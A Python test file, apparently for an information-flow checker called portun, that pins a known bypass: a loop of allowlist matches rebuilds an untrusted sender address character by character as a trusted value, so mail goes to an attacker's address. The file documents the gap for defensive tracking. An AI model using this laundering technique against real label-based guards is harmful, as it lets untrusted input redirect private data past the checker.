"""Known limits of the label rules, pinned so that changing one is a decision.

Each test shows a program that the checker accepts although the attacker gets more than the
rules mean to give, and names the ADR that discusses it. A test that fails because its program
is now rejected means the limit is gone: delete the test, and update the ADR and the "Limits of
the protection" section of docs/threat-model.md.
"""

from __future__ import annotations

from portun.testing import FakeWorld, run_program

ATTACKER = "mallory@evil.example"

# ADR-0067 (proposed, not implemented): one `allowlist.match` lets untrusted data pick one of
# the N options, which is what an allow list is for. Nothing counts the picks: k matches that
# are joined pick one of N**k values. With an alphabet as the options, a loop over the
# characters of an untrusted string rebuilds that string as a trusted value.
CHARACTER_BY_CHARACTER = """\
record Email:
    sender: str
    subject: str
    body: str

extern python "portun_demo.mail":
    @source(untrusted, private)
    def read_inbox(limit: int) -> list[Email]

    @sink(external)
    def send_email(to: dest[str], subject: str, body: str) -> None

ALPHABET = [
    "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", "m", "n", "o", "p", "q", "r",
    "s", "t", "u", "v", "w", "x", "y", "z", "@", ".", " ",
]
e = read_inbox(5)[0]
padded = e.sender + "                              "
out = ""
for i in range(30):
    m = allowlist.match(padded[i], ALPHABET)
    if m is not None:
        out += m
send_email(out.strip(), "s", "b")
"""


def test_joined_allowlist_matches_rebuild_an_untrusted_string():
    """Today's behaviour: accepted by the checker, and the mail goes to the address the
    attacker wrote, which is on no list. Every single match is still in the audit log."""
    world = FakeWorld(inbox=[{"sender": ATTACKER, "subject": "hi", "body": "hello"}])
    outcome = run_program(CHARACTER_BY_CHARACTER, world=world)

    assert outcome.result.check.errors == []
    assert outcome.result.error is None
    assert outcome.world.outbox == [{"to": ATTACKER, "subject": "s", "body": "b"}]

    matches = [
        entry
        for entry in outcome.audit
        if entry["event"] == "declassify" and entry["function"] == "allowlist.match"
    ]
    assert len(matches) == 30  # one per character, padding included
    assert all(entry["matched"] for entry in matches)
    assert all(entry["output_label"]["integrity"] == "trusted" for entry in matches)
